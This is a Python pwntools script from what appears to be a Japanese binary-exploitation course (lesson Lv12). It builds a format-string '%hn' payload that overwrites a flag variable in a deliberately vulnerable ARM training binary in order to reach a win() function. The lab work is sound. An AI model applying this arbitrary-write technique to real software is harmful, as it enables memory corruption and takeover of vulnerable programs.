"""書式文字列の「書き込み」でアプリのデータを書き換える（Lv12）。

aarch64 の Lv12 / x64 の Lv12 と同じ講義。題材 `hello_armhf_fmt_write` は
Full RELRO（GOT は書けない）・canary・NX で、`g_flag` が `"NO"`。
`%hn` で `g_flag` を `"YES"` に書き換えると `win()` に届く。

**実測で踏んだこと**

  * `g_flag` が `0x30008` だと、下位バイト `0x08`（空白）で `scanf("%s")` が切れる。
    `.data` 側に詰め物を置いて **`0x30010`** に移した（`0x30008` は .bss の詰め物では動かない）
  * この題材では `buf+96` は **29 番目**の引数（GOT 書き換えの題材は 28 番目）。
    フレームが違うので同じ数字を使い回せない — `%N$p` で測り直した
  * 書く値は `"YES\\0"` = `0x00534559`。小さい側（`0x53`）を先に、大きい側（`0x4559`）を後に置く
"""
from pwn import ELF, p32

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(12).encode()
BIN = "hello_armhf_fmt_write"
ADDR_OFF = 96        # 書き込み先アドレスを置く位置（buf 先頭から）
IDX_LO = 29          # buf+96 は %29$p に当たる（この題材で実測）
IDX_HI = 30          # buf+100 は %30$p
FLAG_VALUE = 0x00534559      # "YES\0"


def build_payload(flag_addr: int) -> bytes:
    halves = sorted([(FLAG_VALUE & 0xFFFF, IDX_LO), ((FLAG_VALUE >> 16) & 0xFFFF, IDX_HI)])
    written, spec = 0, b""
    for value, idx in halves:
        delta = (value - written) % 0x10000
        if not spec:
            # 最初の %hn は素で撃つと 0 が入る。幅を位置指定で確保してから書く。
            spec += b"%%%d$%dc%%%d$hn" % (idx, value, idx)
        else:
            if delta:
                spec += b"%%%dc" % delta
            spec += b"%%%d$hn" % idx
        written = value
    addrs = p32(flag_addr) + p32(flag_addr + 2)
    return spec + b"A" * (ADDR_OFF - len(spec)) + addrs


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    flag = elf.symbols["g_flag"]
    log.info(f"g_flag = {flag:#x} / win = {elf.symbols['win']:#x}")

    payload = build_payload(flag)
    if len(payload) > 256 or any(b in (9, 10, 11, 12, 13, 32) for b in payload):
        log.failure(f"ペイロードが撃てない（{len(payload)} バイト / 空白バイト入り）")
        return False

    for attempt in range(1, 4):
        io = spawn(BIN)
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if MARKER in out:
            log.success(f'"NO" → "YES" に書き換えて win に到達（{attempt} 回目）')
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目: rc={rc}")

    log.failure("g_flag を書き換えられなかった")
    return False
